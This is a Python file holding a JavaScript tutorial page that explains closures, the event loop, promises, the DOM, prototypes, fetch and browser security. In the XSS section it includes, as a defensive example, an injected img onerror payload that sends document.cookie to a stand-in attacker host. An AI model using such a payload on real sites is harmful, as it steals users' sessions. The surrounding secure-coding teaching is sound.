# -*- coding: utf-8 -*-
"""Deep page: JavaScript."""

PAGE = {
 'title': 'JavaScript',
 'standfirst': 'One language, two runtimes, and about six ideas that explain almost every bug you will ever write: values and references, closures, the event loop, promises, the DOM, and what this points at.',
 'what': {
  'plain': 'JavaScript is a single-threaded language that runs in a browser and on a server. It executes one function at a time, hands slow work to the host, and picks up the result later. Almost everything that feels strange about it follows from that one design choice plus the way values are copied and shared.',
  'picture': 'A page has a search box. Typing fires an input event, a debounce timer waits 300ms, a fetch goes out, the response arrives as a microtask, a promise resolves, and the results are rendered into the DOM. One thread did all of that, in a fixed order, without ever blocking on the network.',
  'aside': 'You will spend most of your time reading other people\'s JavaScript in a browser devtools panel. The skill that pays is knowing where the work actually happened, which is why the event loop and the network panel matter more than syntax.',
 },
 'why': {
  'problem': 'Every interface a student will build for a job is JavaScript: the page, the app, the dashboard. It is also the only language that runs in a browser, so it is not optional. The failure modes, however, are not syntax errors: they are ordering, state, and the difference between a copy and a shared reference.',
  'before': 'Before modules and promises, browser JavaScript was a script tag and callbacks, and a page with several libraries fought over globals. Promises, async/await and ES modules turned it into a language you can build a large application in, which is why "learn JavaScript" now means more than learning syntax.',
  'aside': 'Node.js matters here for one reason: it is the same language with the same event loop, so a bug you learn to spot in a click handler is the same bug in a request handler.',
 },
 'concepts': [
  {'name': 'Values, types and variables',
   'body': 'There are seven primitives (string, number, boolean, null, undefined, symbol, bigint) and everything else is an object. Primitives are copied by value; objects and arrays are copied by reference, so two variables can point at the same array and one mutation shows up in both. `const` stops the binding being reassigned, not the object being changed, which is why `const` arrays still push. Number is a float64, so money arithmetic in floats drifts.',
   'code': 'const a = [1, 2, 3];\nconst b = a;              // same array, not a copy\nb.push(4);\nconsole.log(a);           // [1, 2, 3, 4]  <- a changed too\n\nconst c = [...a];         // shallow copy\nconst deep = structuredClone(a);\n\nconsole.log(0.1 + 0.2);   // 0.30000000000000004\nconsole.log(typeof null); // "object"  <- a 30-year-old bug\nconsole.log(1 == "1");    // true      <- coercion\nconsole.log(1 === "1");   // false     <- use this\n\nlet x = 10;\n{ let x = 20; }           // block scope, outer x untouched\nconsole.log(x);           // 10'},
  {'name': 'Functions, scope and closures',
   'body': 'A function remembers the scope it was created in, not the one it is called from. That is a closure, and it is how a counter keeps its count, how a memo cache survives, and how every React hook holds state. It is also how a handler accidentally keeps a removed DOM node alive for the life of the page. The classic bug is a loop that creates functions sharing one `var` binding, so every callback sees the last value.',
   'code': 'function counter() {\n  let n = 0;\n  return () => ++n;          // closes over n\n}\nconst next = counter();\nnext(); next();              // 2\n\n// the loop bug\nfor (var i = 0; i < 3; i++) setTimeout(() => console.log(i));  // 3 3 3\nfor (let j = 0; j < 3; j++) setTimeout(() => console.log(j));  // 0 1 2\n\n// memoisation is a closure holding a cache\nfunction memo(fn) {\n  const cache = new Map();\n  return (k) => cache.has(k) ? cache.get(k) : (cache.set(k, fn(k)), cache.get(k));\n}'},
  {'name': 'Objects, arrays and the methods that matter',
   'body': 'Most application code is moving data through arrays. `map` returns a new array of the same length, `filter` returns a shorter one, `reduce` collapses to anything, `find` returns the first match or undefined, and `sort` mutates in place and compares as strings unless you pass a comparator. Reach for these instead of a `for` loop with a `push`, and the code says what it does rather than how.',
   'code': 'const orders = [{ id: 1, total: 900, paid: true }, { id: 2, total: 400, paid: false }];\n\nconst totals = orders.map(o => o.total);                 // [900, 400]\nconst unpaid = orders.filter(o => !o.paid);              // [order 2]\nconst sum = orders.reduce((acc, o) => acc + o.total, 0); // 1300\nconst one = orders.find(o => o.id === 2);                // order 2, or undefined\n\n// sort mutates and compares as strings by default\n[10, 9, 100].sort();                    // [10, 100, 9]\n[10, 9, 100].sort((a, b) => a - b);     // [9, 10, 100]\n\n// entries and fromEntries turn an object into something you can iterate\nObject.fromEntries(Object.entries({ a: 1 }).map(([k, v]) => [k, v * 2]));  // { a: 2 }'},
  {'name': 'The event loop',
   'body': 'JavaScript has one call stack. Slow work goes to the host, which puts a callback on a queue when it finishes, and the loop runs that callback when the stack is empty. Microtasks (promise callbacks) drain completely before the next macrotask (timers, I/O), which is why a `.then` always beats a `setTimeout(0)`. A long synchronous loop blocks everything: no rendering, no clicks, no timers. This site has a full page on the event loop, linked at the end of this one, which traces the queues, the render steps and the cases where the order surprises people.',
   'code': 'console.log("1");\nsetTimeout(() => console.log("2"), 0);\nPromise.resolve().then(() => console.log("3"));\nconsole.log("4");\n// 1 4 3 2   <- all sync code, then microtasks, then timers\n\n// this blocks the page for a second: nothing renders, no click is handled\nconst end = Date.now() + 1000;\nwhile (Date.now() < end) {}\n\n// the fix for heavy work: yield between chunks\nasync function process(items) {\n  for (let i = 0; i < items.length; i++) {\n    handle(items[i]);\n    if (i % 500 === 0) await new Promise(r => setTimeout(r));  // let the UI breathe\n  }\n}'},
  {'name': 'Promises and async/await',
   'body': 'A promise is a placeholder for a value with three states: pending, fulfilled, rejected. `async`/`await` is the same mechanism written so it reads top to bottom, and an `await` inside an `async` function suspends only that function, not the thread. Two awaits written one after another run sequentially; `Promise.all` runs them together. An un-awaited promise swallows its own rejection, which is how failures disappear silently.',
   'code': '// sequential: 2 round trips\nconst user = await getUser(id);\nconst orders = await getOrders(id);\n\n// parallel: 1 round trip of time\nconst [u, o] = await Promise.all([getUser(id), getOrders(id)]);\n\n// allSettled when one failure should not kill the rest\nconst results = await Promise.allSettled(urls.map(fetch));\nconst ok = results.filter(r => r.status === "fulfilled").map(r => r.value);\n\n// cancellation, which every search box needs\nconst ctl = new AbortController();\nfetch(url, { signal: ctl.signal });\nctl.abort();                          // rejects with AbortError\n\ntry { await risky(); } catch (e) { console.error(e); }   // always catch'},
  {'name': 'The DOM and events',
   'body': 'The browser parses HTML into a tree, and your code reads and changes that tree. Events bubble from the target up through its ancestors, so one listener on a container handles a list of any length: that is event delegation, and it is the difference between ten listeners and ten thousand. `textContent` sets text; `innerHTML` parses HTML, which is how user input becomes an XSS hole.',
   'code': 'const list = document.querySelector("#orders");\n\n// one listener, works for rows added later\nlist.addEventListener("click", (e) => {\n  const row = e.target.closest("[data-id]");\n  if (!row) return;\n  openOrder(row.dataset.id);\n});\n\n// text is safe, HTML is not\nel.textContent = userComment;                 // safe\nel.innerHTML = userComment;                   // XSS if it contains <img onerror="steal()">\n\n// batch DOM writes, then read, to avoid layout thrash\nconst frag = document.createDocumentFragment();\nrows.forEach(r => frag.appendChild(renderRow(r)));\nlist.replaceChildren(frag);'},
  {'name': 'this, and why it bites',
   'body': '`this` is decided by how a function is called, not where it was written. Called as a method, it is the object; called bare, it is undefined in strict mode and the global object in sloppy mode; called with `new`, it is the new object. Arrow functions have no `this` of their own and take it from the enclosing scope, which is why they fix most `this` bugs. The classic failure is passing a method as a callback and losing its object.',
   'code': 'const cart = {\n  items: [1, 2, 3],\n  total() { return this.items.length; },\n};\n\ncart.total();                    // 3\nconst fn = cart.total;\nfn();                            // TypeError: this is undefined (strict mode)\n\nbutton.addEventListener("click", cart.total);            // broken\nbutton.addEventListener("click", () => cart.total());    // fixed by the arrow\n\n// bind when you need a stable reference\nconst bound = cart.total.bind(cart);\nsetTimeout(bound, 100);\n\nclass Timer {\n  n = 0;\n  tick = () => { this.n++; };    // class field arrow: this is the instance\n}'},
  {'name': 'Modules and the browser\'s storage',
   'body': '`import`/`export` keeps code in files with explicit dependencies, and a module\'s top level runs once. The browser gives you three storages: `localStorage` (strings, about 5MB, survives restarts), `sessionStorage` (dies with the tab) and IndexedDB (large structured data, asynchronous). All of them are readable by any script on the page, so a token in localStorage is a token any XSS can steal; cookies with HttpOnly are the safer place for sessions.',
   'code': '// math.js\nexport const add = (a, b) => a + b;\nexport default function mul(a, b) { return a * b; }\n\n// app.js\nimport mul, { add } from "./math.js";\n\n// storage is strings only, so everything round-trips through JSON\nlocalStorage.setItem("cart", JSON.stringify(cart));\nconst cart = JSON.parse(localStorage.getItem("cart") ?? "[]");\n\n// quota errors are real and must be caught\ntry { localStorage.setItem("big", hugeString); }\ncatch (e) { console.warn("storage full", e.name); }   // QuotaExceededError'},
  {'name': 'Coercion, truthiness and equality',
   'body': 'Two equals signs convert before comparing, three do not, and the conversions are not symmetric: null equals undefined, 0 equals an empty string, and an empty array equals false. The falsy set is short enough to memorise: false, 0, -0, 0n, an empty string, null, undefined and NaN. Everything else is truthy, including the string "0", an empty array and an empty object. NaN is not equal to itself, so a comparison against it is always false and Number.isNaN is the check you want. Object.is differs from three equals signs in exactly two cases: it says NaN equals NaN, and it says -0 does not equal 0. The rule that keeps you out of trouble is to write the strict operator and to convert once, deliberately, at the boundary where data arrives, rather than letting a hidden conversion happen inside a comparison in a different file.',
   'code': """console.log(null == undefined);    // true
console.log(null === undefined);   // false
console.log(0 == "");              // true
console.log([] == false);          // true
console.log([1] == 1);             // true
console.log("0" == false);         // true
console.log(NaN === NaN);          // false
console.log(Object.is(NaN, NaN));  // true
console.log(Object.is(-0, 0));     // false

console.log(Boolean(""));    // false
console.log(Boolean("0"));   // true
console.log(Boolean([]));    // true
console.log(Boolean(0n));    // false

// convert once, at the edge, and throw rather than carrying a NaN
const qty = Number.parseInt(raw.qty, 10);
if (Number.isNaN(qty)) throw new Error("qty is not a number: " + raw.qty);"""},
  {'name': 'Scope, hoisting and the temporal dead zone',
   'body': 'A var is scoped to the function and hoisted with the value undefined, so reading it before its declaration gives undefined instead of an error. let and const are scoped to the block and hoisted without a value: the span between the start of the block and the declaration is the temporal dead zone, and touching the binding there throws a ReferenceError. Function declarations are hoisted with their body, so calling one above its definition works; function expressions and class declarations are not, and a class read in its dead zone throws. The practical consequence is that the order of a file tells you less than the order of execution, which is how a function that reads a module level let can work when imported second and fail when imported first.',
   'code': """console.log(typeof notDeclared);   // "undefined": typeof is safe on a missing name
console.log(hoistedVar);           // undefined, because var is hoisted
var hoistedVar = 1;

try {
  console.log(inDeadZone);
} catch (e) {
  console.log(e.name);             // ReferenceError
}
let inDeadZone = 2;

greet();                           // works: a function declaration hoists
function greet() { console.log("hi"); }

try {
  notHoisted();
} catch (e) {
  console.log(e.name);             // TypeError: notHoisted is not a function
}
var notHoisted = function () {};

try {
  new Thing();
} catch (e) {
  console.log(e.name);             // ReferenceError: a class is not hoisted
}
class Thing {}"""},
  {'name': 'Prototypes and the prototype chain',
   'body': 'Every object has a prototype, and a property lookup walks that chain until it finds the key or reaches null. Object.create builds an object with a chosen prototype, a constructor function gives its instances the object on its prototype property, and class is syntax over the same mechanism. instanceof walks the chain looking for the constructor prototype, which is why it is true for a subclass and false for a plain object with the same shape. Two consequences matter in practice. Methods live on the prototype and are shared, so adding one to Array.prototype changes every array on the page and can collide with a library. And an object built from JSON with a __proto__ key can rewrite its own chain, which is the prototype pollution hole, so prefer Object.hasOwn over the in operator when you mean the object own data.',
   'code': """const animal = { speak() { return "generic noise"; } };
const dog = Object.create(animal);
dog.name = "Rex";

console.log(dog.speak());                     // generic noise, found on the chain
console.log(Object.hasOwn(dog, "speak"));     // false
console.log("speak" in dog);                  // true

function Counter() { this.n = 0; }
Counter.prototype.inc = function () { return ++this.n; };

const c = new Counter();
console.log(c.inc(), c.inc());                // 1 2
console.log(c instanceof Counter);            // true

class Base {}
class Sub extends Base {}
console.log(new Sub() instanceof Base);       // true
console.log(Object.getPrototypeOf(Sub) === Base);  // true
console.log(Object.getPrototypeOf(animal));   // Object.prototype"""},
  {'name': 'Classes, private fields and inheritance',
   'body': 'A class body holds a constructor, methods that live on the prototype, static members that live on the class, and fields that are initialised per instance. A field written with a hash is a real private field: it is not a property, so it cannot be read or written from outside and it does not appear in Object.keys. super calls the parent constructor or method, and a subclass constructor has to call super before it touches this. Methods are not bound, so passing one as a callback loses this, which is why an arrow class field is the usual fix for a handler. A class declaration is not hoisted like a function declaration, so the order of definitions in a file matters once two classes reference each other.',
   'code': """class Account {
  #balance = 0;
  static count = 0;

  constructor(owner) {
    this.owner = owner;
    Account.count++;
  }

  deposit(n) {
    if (n <= 0) throw new RangeError("deposit must be positive");
    this.#balance += n;
    return this;
  }

  get balance() { return this.#balance; }

  handleClick = () => { console.log(this.owner + " clicked"); };
}

class Savings extends Account {
  constructor(owner, rate) {
    super(owner);
    this.rate = rate;
  }
  deposit(n) { return super.deposit(Math.round(n * (1 + this.rate))); }
}

const s = new Savings("Asha", 0.05);
s.deposit(100);
console.log(s.balance, Account.count);        // 105 1
console.log(Object.keys(s).sort());           // [ 'handleClick', 'owner', 'rate' ]
try { s.balance = 999; } catch (e) { console.log(e.name); }   // TypeError"""},
  {'name': 'Iterators, generators and for of',
   'body': 'for of works on anything with a Symbol.iterator method: arrays, strings, Map, Set and a generator. An iterator is an object with a next method that returns a value and a done flag, and a generator function builds one without you writing the state machine by hand. Generators are lazy, so an endless sequence is fine as long as the consumer stops asking, and that is how a paginated API is consumed without holding every page in memory. The two loops are different tools: for in walks enumerable string keys including inherited ones, which is almost never what you want on an array, and for of walks values. A custom object becomes iterable by defining the symbol method, which is also what makes spread and destructuring work on it.',
   'code': """function* idGenerator(start = 1) {
  let n = start;
  while (true) yield n++;
}

const ids = idGenerator(100);
console.log(ids.next().value, ids.next().value);   // 100 101

for (const id of idGenerator(1)) {
  if (id > 3) break;                               // lazy: only four values were made
  console.log(id);                                 // 1 2 3
}

const range = {
  from: 1,
  to: 3,
  *[Symbol.iterator]() {
    for (let i = this.from; i <= this.to; i++) yield i;
  },
};
console.log([...range]);                           // [1, 2, 3]

const counts = new Map([["a", 1], ["b", 2]]);
for (const [k, v] of counts) console.log(k, v);    // a 1, then b 2

const arr = [10, 20];
arr.extra = "not an index";
for (const k in arr) console.log(k);               // 0, 1, extra"""},
  {'name': 'Map, Set and WeakMap',
   'body': 'An object used as a dictionary converts its keys to strings, so the number 1 and the string "1" land on the same entry, and a __proto__ key is a hazard. Map keeps key identity and insertion order, accepts any key type, and reports size, which a plain object does not. Set is the same idea for values and is the shortest way to deduplicate an array. WeakMap and WeakSet hold their keys weakly: an entry disappears when nothing else references the key, which is what makes them right for attaching data to a DOM node or for a cache keyed by an object. Weak collections cannot be enumerated, and that is the trade for not leaking. Reach for Map when the keys are not strings or when you need a size and a guaranteed order, and for an object when the shape is fixed and known.',
   'code': """const m = new Map();
m.set(1, "number key");
m.set("1", "string key");
console.log(m.size, m.get(1), m.get("1"));   // 2 number key string key

const s = new Set([1, 2, 2, 3]);
console.log([...s]);                          // [1, 2, 3]

// the same thing with an object collapses the two keys into one
const o = {};
o[1] = "number key";
o["1"] = "string key";
console.log(Object.keys(o));                  // [ '1' ]
console.log(o[1]);                            // string key

// a WeakMap entry goes when the key goes
const meta = new WeakMap();
let node = { id: 1 };
meta.set(node, { clicks: 0 });
console.log(meta.get(node).clicks);           // 0
node = null;                                  // the entry is now collectable
console.log(meta.has({ id: 1 }));             // false: identity, not shape"""},
  {'name': 'Errors: throwing, catching and where async errors go',
   'body': 'An error is a value, so throw can throw anything, but throwing an Error subclass keeps the stack and gives the reader a name to match on. try, catch and finally run in a fixed order, and finally runs whether the block threw or returned, which makes it the place for cleanup. A caught error should be handled or rethrown, never swallowed, because a silent catch turns a crash into wrong data that looks like a normal result. Asynchronous code breaks the mental model: a rejection inside a promise nobody awaits does not reach the surrounding try, it becomes an unhandled rejection. In a browser that surfaces as an event on window, on a server it can end the process, which is the difference between a bug and an outage. Await the promise, or attach a catch where the promise is created.',
   'code': """class ValidationError extends Error {
  constructor(field, message) {
    super(message);
    this.name = "ValidationError";
    this.field = field;
  }
}

function parseOrder(raw) {
  if (!raw.id) throw new ValidationError("id", "order needs an id");
  return { id: raw.id, total: Number(raw.total) };
}

try {
  parseOrder({ total: "10" });
} catch (e) {
  if (e instanceof ValidationError) console.log("bad field:", e.field);  // id
  else throw e;                                                          // not mine: rethrow
} finally {
  console.log("done");                                                   // runs either way
}

// a rejection nobody awaits is not caught by the try above
function fireAndForget() {
  Promise.reject(new Error("boom"));
}
fireAndForget();                          // an unhandledRejection, not a throw here

// awaited, so the failure is visible at the call site
try {
  await Promise.reject(new Error("boom"));
} catch (e) {
  console.log("caught:", e.message);
}"""},
  {'name': 'JSON, cloning and what serialization loses',
   'body': 'JSON.stringify drops functions and undefined values, turns a Date into an ISO string, turns NaN and Infinity into null, and throws on a BigInt or a circular structure. JSON.parse gives back plain objects: a date stays a string, a Map becomes an empty object, and a class instance loses its prototype. That is why a value that has been through an API is not the same value you sent, and why a date comparison after a round trip needs an explicit parse. structuredClone is the built in deep clone: it keeps Date, Map, Set, ArrayBuffer and circular references, and it throws on functions. For a shallow copy, spread. For a deep copy of plain data, structuredClone is the right tool and the JSON trick is the one to stop reaching for.',
   'code': """const original = {
  when: new Date("2026-01-02T03:04:05Z"),
  tags: new Set(["a"]),
  n: NaN,
  keep: "text",
  drop: undefined,
};

console.log(JSON.stringify(original));
// {"when":"2026-01-02T03:04:05.000Z","tags":{},"n":null,"keep":"text"}

const roundTrip = JSON.parse(JSON.stringify(original));
console.log(typeof roundTrip.when);          // string, not Date
console.log(roundTrip.tags);                 // {} : a Set does not survive

const clone = structuredClone(original);
console.log(clone.when instanceof Date);     // true
console.log(clone.tags.has("a"));            // true

const circular = { name: "loop" };
circular.self = circular;
console.log(structuredClone(circular).self.name);   // loop
try { JSON.stringify(circular); } catch (e) { console.log(e.name); }  // TypeError

try { structuredClone({ fn: () => 1 }); } catch (e) { console.log(e.name); }  // DataCloneError"""},
  {'name': 'Destructuring, optional chaining and nullish coalescing',
   'body': 'Destructuring pulls values out by shape, with defaults that apply only when the value is undefined, and renaming when the local name would collide. Optional chaining short circuits a chain at the first null or undefined, which is what replaces the ladder of and checks. Nullish coalescing is not a truthiness test: zero or ten is ten, zero with the nullish operator is zero, and that difference is the bug it fixes for counts, prices and empty strings. Both short circuit the right hand side, so an optional call does not run when the object is missing, and neither can be mixed with the older operators without parentheses because the grammar refuses to guess. Defaults in a parameter list apply for undefined only, so passing null explicitly still gets through.',
   'code': """const order = { id: 7, customer: { name: "Asha", address: { city: "Mumbai" } }, total: 0 };

const { id, customer: { name }, missing = "fallback" } = order;
console.log(id, name, missing);               // 7 Asha fallback

const [first, , third] = [10, 20, 30];
console.log(first, third);                    // 10 30

console.log(order.customer?.address?.zip);    // undefined, no throw
console.log(order.shipped?.date);             // undefined
console.log(order.customer.address.zip);      // TypeError: cannot read zip

console.log(order.total || 10);               // 10, which is the bug
console.log(order.total ?? 10);               // 0, which is the fix

function connect({ host = "localhost", port = 5432 } = {}) {
  return host + ":" + port;
}
console.log(connect());                       // localhost:5432
console.log(connect({ port: null }));         // localhost:null"""},
  {'name': 'Memory: leaks, listeners and WeakMap',
   'body': 'Garbage collection frees what is unreachable, so a leak is a reference you did not mean to keep. The four that matter in a browser: a listener on window that is never removed, a timer still running after the component is gone, a closure that captures a detached DOM node, and a cache that grows without an eviction rule. Removing an element from the document does not free it while a handler still points at it. removeEventListener needs the same function reference you added, which is why an inline arrow cannot be removed, and why an AbortController signal is the modern way to remove a whole group of listeners at once. WeakMap is the fix for attaching data to a node, because the entry leaves when the node does.',
   'code': """const controller = new AbortController();
window.addEventListener("resize", onResize, { signal: controller.signal });
window.addEventListener("scroll", onScroll, { signal: controller.signal });
controller.abort();                 // removes both listeners in one call

// a leak: the interval keeps the closure, and the closure keeps the node
function mountBad(el) {
  setInterval(() => { el.textContent = new Date().toISOString(); }, 1000);
}

// the fix: return a way to stop it
function mountGood(el) {
  const handle = setInterval(() => { el.textContent = new Date().toISOString(); }, 1000);
  return () => clearInterval(handle);
}
const stop = mountGood(document.body);
stop();

// a cache keyed by an object must not keep the object alive
const cache = new WeakMap();
function measure(node) {
  if (!cache.has(node)) cache.set(node, node.getBoundingClientRect());
  return cache.get(node);
}"""},
  {'name': 'Debounce, throttle and requestAnimationFrame',
   'body': 'A debounce waits for quiet before it runs, which is right for a search box or a validation call. A throttle runs at most once per interval, which is right for scroll and resize. Both are closures over a timer handle, and both need a cancel and a way to run the last call, or the final keystroke is lost. Anything that writes to the DOM on every event should be scheduled into a frame instead: requestAnimationFrame runs once before the next paint, so ten scroll events in one frame become one read and one write. Alternating a read and a write in a loop is layout thrash, and it is the difference between a list that scrolls smoothly and one that stutters. The cheap version of the same idea is to read all the measurements first, then write all the styles.',
   'code': """function debounce(fn, wait = 300) {
  let t;
  const debounced = (...args) => {
    clearTimeout(t);
    t = setTimeout(() => fn(...args), wait);
  };
  debounced.cancel = () => clearTimeout(t);
  return debounced;
}

function throttle(fn, wait = 100) {
  let last = 0;
  return (...args) => {
    const now = Date.now();
    if (now - last >= wait) { last = now; fn(...args); }
  };
}

const search = debounce((q) => console.log("fetch", q), 300);
search("a"); search("ab"); search("abc");     // one call, with "abc"

// one DOM read per frame, however many events arrive
let queued = false;
window.addEventListener("scroll", () => {
  if (queued) return;
  queued = true;
  requestAnimationFrame(() => {
    console.log(window.scrollY);
    queued = false;
  });
});"""},
  {'name': 'Script loading: defer, async, DOMContentLoaded and load',
   'body': 'A classic script tag blocks parsing: the browser stops building the DOM, fetches, and runs. defer downloads in parallel and runs after parsing, in document order, before DOMContentLoaded. async downloads in parallel and runs as soon as it arrives, so the order is not guaranteed and it may run before the DOM exists. A module script is deferred by default. DOMContentLoaded fires when the HTML is parsed, and load fires later once images and stylesheets are done, so code that measures an image waits for load and code that queries the DOM does not. Getting this wrong produces the two classic bugs: a query that returns null because the script ran first, and a listener attached to a node that a later script replaced.',
   'code': """// in the document, in this order
// <script src="/js/analytics.js" async></script>
// <script src="/js/app.js" defer></script>
// <script type="module" src="/js/main.js"></script>

// a deferred script runs after the HTML is parsed, so this works
const rows = document.querySelectorAll("#orders tr");
console.log(rows.length);

// nodes exist here, but the image bytes may not
document.addEventListener("DOMContentLoaded", () => {
  console.log(document.querySelectorAll("img").length);
});

window.addEventListener("load", () => {
  const img = document.querySelector("img");
  console.log(img.naturalWidth);      // now the bytes have arrived
});

// a dynamic import defers a module until it is needed
async function openEditor() {
  const { Editor } = await import("./editor.js");
  return new Editor();
}"""},
  {'name': 'fetch, CORS and what a response status means',
   'body': 'fetch resolves on any HTTP response, including a 404 or a 500, so checking response.ok is not optional; it rejects only on a network failure or an abort. CORS is the browser enforcing the server permission: a cross-origin request without a matching Access-Control-Allow-Origin fails in the browser with a type error, while the server may have received and answered the request, which is why the devtools console is the only place the real message appears. A request that is not simple, such as a PUT or one with a JSON content type, triggers a preflight OPTIONS the server has to answer. Cookies do not travel cross origin unless the request sets credentials to include and the server names the origin explicitly rather than a wildcard.',
   'code': """async function getJson(url, { signal } = {}) {
  const res = await fetch(url, { headers: { Accept: "application/json" }, signal });
  if (!res.ok) throw new Error("GET " + url + " failed: " + res.status + " " + res.statusText);
  return res.json();
}

try {
  const orders = await getJson("/api/orders");
  console.log(orders.length);
} catch (e) {
  console.log(e.name === "AbortError" ? "cancelled" : e.message);
}

// a cross-origin JSON POST is not a simple request: the browser preflights it
await fetch("https://api.example.com/orders", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ id: 1 }),
  credentials: "include",          // only sent if the server names this origin
});

// a 500 is a resolved response, not a rejection
const res = await fetch("/api/boom");
console.log(res.ok, res.status);   // false 500"""},
  {'name': 'Browser security: XSS, CSP and postMessage origins',
   'body': 'Cross-site scripting is the browser security bug you will actually meet: any string that reaches innerHTML, insertAdjacentHTML, a javascript URL or a template that builds markup is a possible script. textContent is the safe sink, and a framework that escapes by default is safe only until someone reaches for its raw HTML escape hatch. A Content Security Policy is the second line: it refuses inline scripts and unknown origins, so an injected script tag does not run, and it is worth having even when the escaping is correct. postMessage crosses origins, so the receiver must check event.origin against an allowlist and the sender must name a target origin rather than a wildcard, or any framed page can read the message. eval and the Function constructor are the same hole under different names.',
   'code': """// the safe sink
el.textContent = comment;

// the unsafe sink, and what an attacker sends through it
// el.innerHTML = comment;
// comment = <img src=x onerror="fetch('https://evil.example/'+document.cookie)">

function escapeHtml(s) {
  const map = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };
  return s.replace(/[&<>"']/g, (c) => map[c]);
}
el.innerHTML = "<p>" + escapeHtml(comment) + "</p>";

// postMessage: check the origin on the way in, name it on the way out
window.addEventListener("message", (event) => {
  if (event.origin !== "https://app.example.com") return;
  console.log(event.data);
});
iframe.contentWindow.postMessage({ ready: true }, "https://app.example.com");

// a substring check is not an origin check
// "https://app.example.com.evil.test".includes("app.example.com") is true"""},
 ],
 'worked': [
  {'title': 'A search box that waits for you to stop typing',
   'problem': 'A search input fires a request on every keystroke. The server sees ten requests for one word, and answers arrive out of order so the box shows results for "rea" after "react". You need to debounce the input and cancel the request that lost.',
   'steps': [
    {'text': 'Write a debounce that returns a function and keeps the timer in a closure, so each input resets the previous timer.',
     'code': 'function debounce(fn, ms = 300) {\n  let t;\n  return (...args) => {\n    clearTimeout(t);\n    t = setTimeout(() => fn(...args), ms);\n  };\n}'},
    {'text': 'Add an AbortController per request, aborting the previous one when a new query starts.',
     'code': 'let ctl;\nasync function search(q) {\n  ctl?.abort();\n  ctl = new AbortController();\n  const res = await fetch(`/api/search?q=${encodeURIComponent(q)}`, { signal: ctl.signal });\n  return res.json();\n}'},
    {'text': 'Handle the abort rejection explicitly, because an aborted fetch rejects and would otherwise surface as an unhandled error.',
     'code': 'input.addEventListener("input", debounce(async (e) => {\n  try {\n    const results = await search(e.target.value);\n    render(results);\n  } catch (err) {\n    if (err.name !== "AbortError") throw err;   // expected, ignore\n  }\n}));'},
    {'text': 'Verify the behaviour in the network panel: one request per pause in typing, and cancelled requests marked as such.',
     'code': '// typing "react" quickly: 1 request, not 5\n// slow typing: one per pause, previous ones cancelled'}],
   'final': 'One request per pause, out-of-order answers impossible because the loser is cancelled, and no unhandled rejection noise in the console.'},
  {'title': 'Fetching a list, then the details of each item',
   'problem': 'You need twenty orders and the customer for each. Done naively that is twenty-one round trips, and done with `await` inside a loop it is sequential and slow. You also need one failed customer not to break the whole page.',
   'steps': [
    {'text': 'Fetch the list once, then build the detail requests from it rather than fetching inside a loop.',
     'code': 'const orders = await fetch("/api/orders").then(r => r.json());\nconst ids = [...new Set(orders.map(o => o.customerId))];   // dedupe first'},
    {'text': 'Fire the detail requests together with Promise.all, or allSettled if a failure should not sink the page.',
     'code': 'const results = await Promise.allSettled(\n  ids.map(id => fetch(`/api/customers/${id}`).then(r => r.json()))\n);\nconst customers = new Map(\n  results.filter(r => r.status === "fulfilled").map(r => [r.value.id, r.value])\n);'},
    {'text': 'Join in memory instead of in another request, and render with a placeholder for the ones that failed.',
     'code': 'const rows = orders.map(o => ({ ...o, customer: customers.get(o.customerId) ?? null }));'},
    {'text': 'If the list can be large, batch the ids into chunks of twenty so the server is not hit with a thousand parallel requests.',
     'code': 'for (const chunk of chunks(ids, 20)) {\n  const part = await Promise.all(chunk.map(fetchCustomer));\n  part.forEach(c => customers.set(c.id, c));\n}'}],
   'final': 'Two round trips of time instead of twenty-one, a page that still renders when one customer request fails, and no thundering herd on the server.'},
  {'title': 'A form that tells the truth before and after submit',
   'problem': 'A form that only validates on the server makes people wait to learn they forgot the @ sign. A form that only validates in the browser lets bad data through. You need both, and you need the error text to be usable.',
   'steps': [
    {'text': 'Let the browser do what it already does well: types, required, pattern, and constraint validation.',
     'code': '<input type="email" name="email" required>\n<input type="text" name="pincode" inputmode="numeric" pattern="[1-9][0-9]{5}">'},
    {'text': 'Add the checks the browser cannot do, on blur rather than on every keystroke, so the field does not shout while being typed.',
     'code': 'email.addEventListener("blur", () => {\n  const msg = email.validity.typeMismatch ? "That does not look like an email" : "";\n  email.setCustomValidity(msg);\n});'},
    {'text': 'On submit, prevent the default, send the data, and render the server\'s field errors next to the fields rather than in an alert.',
     'code': 'form.addEventListener("submit", async (e) => {\n  e.preventDefault();\n  if (!form.reportValidity()) return;\n  const res = await fetch("/api/signup", { method: "POST", body: new FormData(form) });\n  if (res.status === 422) showFieldErrors(await res.json());\n});'},
    {'text': 'Make the same validation rules run on the server, because the browser is a convenience and not a control.',
     'code': '// server: the same regex and the same required checks, returning {field: message}\n// the client only decides how to display them'}],
   'final': 'A form that answers immediately, cannot be bypassed, and shows the same error in the same place whether the browser or the server caught it.'},
  {'title': 'The log order that surprises everyone, and a this bug in a real handler',
   'problem': 'Two bugs that look unrelated and are the same kind of bug: code that assumes it knows when it runs, and code that assumes it knows what `this` is.',
   'steps': [
    {'text': 'Predict the order first, then run it. Write the prediction down, because being wrong is the lesson.',
     'code': 'console.log("A");\nsetTimeout(() => console.log("B"), 0);\nPromise.resolve().then(() => console.log("C"));\n(async () => { console.log("D"); await null; console.log("E"); })();\nconsole.log("F");\n// A D F C E B   <- sync, then microtasks in order, then the timer'},
    {'text': 'Find the real bug this causes: a state update that reads a value before the awaited call has written it.',
     'code': 'let total = 0;\nasync function add(n) { total += n; }\nadd(5);\nconsole.log(total);       // 0, because add() has not finished\nawait add(5); console.log(total);   // 5'},
    {'text': 'Now the `this` bug in the same codebase: a handler passed as a method reference loses its object.',
     'code': 'const cart = { items: [], add(item) { this.items.push(item); } };\nbutton.onclick = cart.add;        // this is the button, not the cart\nbutton.onclick = () => cart.add(item);   // fixed'},
    {'text': 'Write both as tests, because neither is caught by types and both regress quietly.',
     'code': '// test 1: assert the log order array equals ["A","D","F","C","E","B"]\n// test 2: call the handler and assert cart.items.length === 1'}],
   'final': 'Two bugs named, both reproduced deliberately, and a test for each so the next person does not rediscover them in production.'}],
 'mistakes': [
  {'title': 'Using == instead of ===',
   'wrong': 'if (input.value == 0) { ... }        // "" == 0 is true',
   'right': 'if (Number(input.value) === 0) { ... }',
